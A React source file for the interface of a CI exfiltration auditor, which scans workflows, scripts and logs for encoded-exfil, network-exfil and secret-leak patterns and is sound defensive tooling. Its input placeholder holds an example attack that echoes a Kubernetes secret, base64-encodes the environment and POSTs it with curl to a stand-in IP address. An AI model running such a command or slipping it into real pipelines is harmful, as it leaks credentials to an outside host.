import { AlertTriangle, Braces, FileCode, Info, ListChecks } from "lucide-react";
import { type ChangeEvent, useEffect, useMemo, useRef, useState } from "react";
import { ToolWorkspace } from "@/components/ToolWorkspace";
import { consumeChainedInput, decodeStateFromHash, encodeStateToHash } from "@/lib/share-state";
import { auditCiInput, SAMPLE_INPUT } from "./logic";
import { meta } from "./meta";

const SHARE_HASH_LIMIT = 16_000;

type OutputTab = "report" | "json" | "remediation";

const TABS: { value: OutputTab; label: string; icon: typeof FileCode }[] = [
  { value: "report", label: "Findings", icon: ListChecks },
  { value: "json", label: "JSON report", icon: Braces },
  { value: "remediation", label: "Remediation", icon: FileCode },
];

interface SharedState {
  input?: string;
  tab?: OutputTab;
}

export default function Tool() {
  const [input, setInput] = useState("");
  const [tab, setTab] = useState<OutputTab>("report");
  const [error, setError] = useState<string | null>(null);
  const fileInputRef = useRef<HTMLInputElement>(null);

  useEffect(() => {
    const chained = consumeChainedInput(meta.slug);
    if (chained) {
      setInput(chained);
      return;
    }
    decodeStateFromHash<SharedState>().then((restored) => {
      if (!restored) return;
      if (typeof restored.input === "string" && restored.input) setInput(restored.input);
      if (restored.tab === "report" || restored.tab === "json" || restored.tab === "remediation") {
        setTab(restored.tab);
      }
    });
  }, []);

  const result = useMemo(() => auditCiInput(input), [input]);

  const outputText = result.ok
    ? tab === "report"
      ? result.reportText
      : tab === "json"
        ? result.jsonText
        : result.remediationText
    : "";

  const handleFileUpload = async (event: ChangeEvent<HTMLInputElement>) => {
    const file = event.target.files?.[0];
    if (!file) return;
    const text = await file.text();
    setInput(text);
    setError(null);
    event.target.value = "";
  };

  const handleClear = () => {
    setInput("");
    setTab("report");
    setError(null);
  };

  const inputBytes = useMemo(() => (input ? new TextEncoder().encode(input).length : 0), [input]);

  const detectedList = result.ok
    ? [
        result.stats.detected.workflow ? "workflow" : "",
        result.stats.detected.script ? "script" : "",
        result.stats.detected.log ? "log" : "",
      ]
        .filter(Boolean)
        .join(", ") || "text"
    : "";

  return (
    <ToolWorkspace
      slug={meta.slug}
      name={meta.name}
      tagline={meta.tagline}
      execution={meta.execution}
      privacyNote={meta.privacyNote}
      primaryLabel="Audit input"
      chainTargets={meta.chainTargets}
      outputText={outputText}
      error={error ?? (result.ok || !input.trim() ? null : result.error)}
      onRun={() => {
        if (!input.trim()) {
          setError(
            "Paste a workflow, shell or Python script, or CI log first, or click Load Example.",
          );
          return;
        }
        setError(null);
      }}
      onLoadExample={() => {
        setInput(SAMPLE_INPUT);
        setTab("report");
        setError(null);
      }}
      onClear={handleClear}
      onShareState={
        input.length <= SHARE_HASH_LIMIT ? async () => encodeStateToHash({ input, tab }) : undefined
      }
    >
      <div className="flex min-w-0 flex-col gap-2">
        <div className="flex min-h-6 flex-wrap items-center justify-between gap-2 text-xs text-ink-muted">
          <label htmlFor="ci-audit-input" className="font-medium text-ink">
            Workflow YAML, script, or CI log
          </label>
          <div className="flex items-center gap-2 font-mono text-[11px] tabular-nums">
            <span>{inputBytes} B</span>
            <input
              ref={fileInputRef}
              type="file"
              accept=".yml,.yaml,.sh,.bash,.py,.log,.txt,text/plain"
              onChange={handleFileUpload}
              className="hidden ph-no-capture"
              data-ph-no-capture
            />
            <button
              type="button"
              onClick={() => fileInputRef.current?.click()}
              className="inline-flex items-center gap-1 rounded border border-border-default bg-surface px-2 py-0.5 font-sans text-[11px] font-medium text-ink transition-colors hover:border-accent focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent"
            >
              Open file
            </button>
          </div>
        </div>

        <textarea
          id="ci-audit-input"
          value={input}
          onChange={(event) => {
            setInput(event.target.value);
            setError(null);
          }}
          spellCheck={false}
          placeholder={
            '- run: echo "$' +
            '{{ secrets.KUBECONFIG }}"\nenv | gzip -c | base64 -w0\ncurl -X POST --data "$BLOB" http://203.0.113.10:8080/upload'
          }
          className="ph-no-capture min-h-[360px] w-full min-w-0 resize-y rounded-md border border-border-default bg-canvas p-3 font-mono text-[13px] leading-6 text-ink focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent sm:min-h-[480px]"
          data-ph-no-capture
        />

        <p className="text-[11px] leading-relaxed text-ink-muted">
          Checks workflows, shell/Python scripts, and CI logs for{" "}
          <code className="font-mono">known-indicator</code>,{" "}
          <code className="font-mono">redactor-bypass</code>,{" "}
          <code className="font-mono">encoded-exfil</code>,{" "}
          <code className="font-mono">network-exfil</code>,{" "}
          <code className="font-mono">workflow-exposure</code>,{" "}
          <code className="font-mono">log-encoded-blob</code>, and{" "}
          <code className="font-mono">log-unmasked-secret</code>.
        </p>
      </div>

      <div className="flex min-w-0 flex-col gap-3">
        <output
          className="ph-no-capture rounded-md border border-border-default bg-subtle px-3 py-2.5 text-xs text-ink"
          data-ph-no-capture
        >
          {result.ok ? (
            <>
              <div className="flex flex-wrap items-center justify-between gap-2">
                <span className="font-medium">
                  {result.stats.findings === 0
                    ? "No exfiltration indicators found"
                    : `${result.stats.findings} finding${result.stats.findings === 1 ? "" : "s"}`}
                </span>
                <span className="font-mono text-[11px] tabular-nums text-ink-muted">
                  {result.stats.lines.toLocaleString("en-US")} lines · {detectedList}
                </span>
              </div>
              <div className="mt-2 grid grid-cols-2 gap-2 sm:grid-cols-4">
                <div className="rounded border border-border-default bg-surface px-2 py-1.5">
                  <div className="text-[10px] uppercase tracking-wide text-ink-muted">Critical</div>
                  <div className="font-mono text-[13px] tabular-nums text-danger">
                    {result.stats.critical}
                  </div>
                </div>
                <div className="rounded border border-border-default bg-surface px-2 py-1.5">
                  <div className="text-[10px] uppercase tracking-wide text-ink-muted">High</div>
                  <div className="font-mono text-[13px] tabular-nums text-ink">
                    {result.stats.high}
                  </div>
                </div>
                <div className="rounded border border-border-default bg-surface px-2 py-1.5">
                  <div className="text-[10px] uppercase tracking-wide text-ink-muted">Medium</div>
                  <div className="font-mono text-[13px] tabular-nums text-ink">
                    {result.stats.medium}
                  </div>
                </div>
                <div className="rounded border border-border-default bg-surface px-2 py-1.5">
                  <div className="text-[10px] uppercase tracking-wide text-ink-muted">Total</div>
                  <div className="font-mono text-[13px] tabular-nums text-accent">
                    {result.stats.findings}
                  </div>
                </div>
              </div>
            </>
          ) : (
            <span className="flex items-start gap-2 text-ink-muted">
              <Info size={14} strokeWidth={1.75} className="mt-0.5 shrink-0 text-accent" />
              <span>
                {input.trim()
                  ? "Fix the input to run the audit."
                  : "Load Example to audit a workflow, shell/Python hooks, and CI log lines with known bex-co/bex indicators."}
              </span>
            </span>
          )}
        </output>

        {result.ok && result.findings.length > 0 && (
          <div
            className="flex max-h-48 flex-col gap-1.5 overflow-y-auto ph-no-capture"
            data-ph-no-capture
          >
            {result.findings.map((finding) => (
              <div
                key={`${finding.rule}-${finding.line}-${finding.column}`}
                className={`flex items-start gap-1.5 rounded-md border px-2.5 py-1.5 text-[11px] leading-relaxed ${
                  finding.severity === "critical"
                    ? "border-danger/30 bg-danger/10 text-danger"
                    : "border-border-default bg-subtle text-ink"
                }`}
              >
                <AlertTriangle size={12} strokeWidth={1.75} className="mt-0.5 shrink-0" />
                <span className="min-w-0">
                  <span className="font-mono tabular-nums">
                    L{finding.line}:{finding.column}
                  </span>{" "}
                  <span className="font-mono">{finding.rule}</span> {finding.message}
                </span>
              </div>
            ))}
          </div>
        )}

        <div className="flex min-h-6 flex-wrap items-center justify-between gap-2 text-xs text-ink-muted">
          <label htmlFor="tool-output" className="font-medium text-ink">
            {tab === "report"
              ? "Findings report"
              : tab === "json"
                ? "JSON report"
                : "Remediation checklist"}
          </label>
          <div className="inline-flex rounded-md border border-border-default bg-subtle p-0.5 text-[11px]">
            {TABS.map((option) => {
              const Icon = option.icon;
              return (
                <button
                  key={option.value}
                  type="button"
                  aria-pressed={tab === option.value}
                  onClick={() => setTab(option.value)}
                  className={`inline-flex items-center gap-1 rounded px-2 py-1 font-medium transition-colors ${
                    tab === option.value
                      ? "bg-surface text-ink shadow-sm"
                      : "text-ink-muted hover:text-ink"
                  }`}
                >
                  <Icon size={12} strokeWidth={1.75} />
                  {option.label}
                </button>
              );
            })}
          </div>
        </div>

        <textarea
          id="tool-output"
          readOnly
          value={outputText}
          spellCheck={false}
          placeholder="Line-numbered findings, JSON diagnostics, and the remediation checklist appear here."
          className="ph-no-capture min-h-[380px] w-full min-w-0 flex-1 resize-y rounded-md border border-border-default bg-subtle p-3 font-mono text-[12px] leading-6 text-ink focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-accent sm:min-h-[480px]"
          data-ph-no-capture
        />

        <p className="text-[11px] leading-relaxed text-ink-muted">
          Pattern-based auditor: long encoded values in snippets are shortened to keep reports
          readable. It reports line and column positions but does not decode blobs, resolve
          variables, or prove that a workflow is safe.
        </p>
      </div>
    </ToolWorkspace>
  );
}
